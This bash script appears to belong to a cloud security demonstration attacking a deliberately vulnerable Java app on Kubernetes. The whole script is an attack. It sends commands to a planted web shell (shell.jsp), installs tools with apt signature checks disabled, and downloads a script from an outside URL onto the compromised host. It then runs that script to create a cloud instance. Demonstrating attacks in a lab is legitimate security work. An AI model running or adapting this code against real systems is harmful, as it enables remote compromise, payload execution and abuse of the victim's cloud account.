#!/bin/bash
OUT=0

export HOST=$(kubectl get svc app1-java-vuln-app-service -n app1 -o jsonpath='{.status.loadBalancer.ingress[*].hostname}')

echo
echo $HOST
echo

# Read environment variables
chmod +x infra/outputs/variables.env
source ./infra/outputs/variables.env

# Define the URL of the script and the desired filename
#SCRIPT_URL="https://oppty-dev.myprismacloud.com/exploitation/create-e2-instance.sh"
SCRIPT_NAME="createInstance.sh"
REGION="us-east-2"

# Helper function to remote execute commands
remote_exec () {
    echo "[+] Executing $2"
    OUT=$(curl -s --data-urlencode "cmd=$2" "http://${HOST}/shell.jsp" | tr -d '\0')
    echo
    echo
}

#remote_exec OUT "apt update"
#remote_exec OUT "apt install curl unzip awscli jq -y"

remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true update"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install curl -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install unzip -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install awscli -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install jq -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install dos2unix -y"

# Download the script to the remote machine and force the filename
remote_exec OUT "curl -o $SCRIPT_NAME $SCRIPT_URL_VM"
remote_exec OUT "dos2unix createInstance.sh"

# Make the script executable
remote_exec OUT "chmod +x $SCRIPT_NAME"

# Confirm the script is now executable
remote_exec OUT "./$SCRIPT_NAME $REGION"

echo "$OUT"
